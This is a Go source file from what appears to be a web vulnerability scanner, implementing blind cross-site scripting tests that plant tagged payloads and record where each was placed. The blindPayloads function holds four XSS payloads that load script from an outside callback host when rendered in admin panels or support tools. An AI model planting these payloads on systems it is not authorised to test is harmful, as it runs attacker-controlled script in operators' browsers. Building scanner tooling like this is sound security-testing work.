package scanner

import (
	"context"
	"fmt"
	"strings"
	"sync"

	"github.com/r1s1226/rscan/internal/detect"
	"github.com/r1s1226/rscan/internal/model"
)

// BlindPlant is the record of one blind planting.
type BlindPlant struct {
	ID       string // unique identifier, used to look the planting site back up when the callback arrives
	URL      string
	Method   string
	Param    string
	Location model.ParamLocation
	Payload  string
}

// blindPayloads builds the blind payloads.
//
// blind targets the positions where the result cannot be seen on the spot: support tickets,
// back-office logs, admin panels, email notifications. When the data is rendered in those
// places, what it fires is the browser of an operator or a support agent, the scanner never
// sees the response, so the only way to confirm is an out-of-band callback.
//
// Every payload carries a unique ID. When the callback arrives, the ID is enough to look up
// which parameter it was planted through -- without that step, a callback that arrives still
// tells you nothing about how to reproduce it.
func blindPayloads(callback, id string) []string {
	base := strings.TrimSuffix(callback, "/") + "/" + id
	return []string{
		`"><script src=` + base + `></script>`,
		`'"></textarea><script src=` + base + `></script>`,
		`<img src=x onerror=import('` + base + `')>`,
		`javascript:import('` + base + `')`,
	}
}

// ScanBlind plants blind payloads into the writable injection points.
//
// This step really does send attack payloads, so it only runs when a callback URL is given
// explicitly. It produces no vulnerability verdict -- the verdict waits for the callback to
// arrive, which may be minutes, or days, later. What the scanner can do is record the planting
// sites clearly, so that there is evidence to check when the callback arrives.
func (s *Scanner) ScanBlind(ctx context.Context, points []*model.InjectionPoint, callback string) []BlindPlant {
	if callback == "" || len(points) == 0 {
		return nil
	}

	var (
		mu     sync.Mutex
		plants []BlindPlant
		wg     sync.WaitGroup
		semCh  = make(chan struct{}, s.cfg.Concurrency)
		total  = len(points)
		done   int
	)

	for _, p := range points {
		if ctx.Err() != nil {
			break
		}
		wg.Add(1)
		semCh <- struct{}{}
		go func(p *model.InjectionPoint) {
			defer wg.Done()
			defer func() { <-semCh }()

			id := "b" + detect.RandToken(10)
			var planted []BlindPlant
			limited := false // the planting that got registered received a rate limited response

			for _, pv := range blindPayloads(callback, id) {
				if ctx.Err() != nil {
					return
				}
				req := inject(p, pv)
				s.Stats.PayloadsSent.Add(1)
				resp, err := s.cli.Do(ctx, req)
				if err != nil {
					continue
				}
				if resp.RateLimited {
					// the payload most likely did not arrive: the planting table is registered as before (both the request sequence and the table are identical to before), it is only noted truthfully in the progress.
					s.noteAuxInconclusive(req.URL)
				}
				if resp.Blocked {
					s.noteBlocked(req.URL)
					continue
				}
				limited = resp.RateLimited
				planted = append(planted, BlindPlant{
					ID: id, URL: effectiveURL(req), Method: req.Method,
					Param: p.Name, Location: p.Location, Payload: pv,
				})
				break // one payload per injection point is enough, more only adds noise for the other side
			}

			mu.Lock()
			plants = append(plants, planted...)
			done++
			n := done
			mu.Unlock()

			if s.Progress != nil {
				result := "planted " + id
				if len(planted) == 0 {
					result = "planting failed"
				} else if limited {
					result += " (target rate limited, may not have arrived)"
				}
				s.Progress(Event{
					Stage: "blind", Done: n, Total: total,
					Method: p.Base.Method, URL: shortURL(p.Base.URL),
					Param: p.Name, Result: result,
				})
			}
		}(p)
	}
	wg.Wait()
	return plants
}

// BlindTable arranges the planting records into a readable lookup table.
func BlindTable(plants []BlindPlant, callback string) string {
	if len(plants) == 0 {
		return ""
	}
	var b strings.Builder
	fmt.Fprintf(&b, "blind planting records (callback URL %s)\n", callback)
	fmt.Fprintf(&b, "when a callback arrives, look the ID in its path up in the table below to locate the injection point.\n\n")
	for _, p := range plants {
		fmt.Fprintf(&b, "  %s  %s %s  parameter %s (%s)\n",
			p.ID, p.Method, p.URL, p.Param, p.Location)
	}
	return b.String()
}
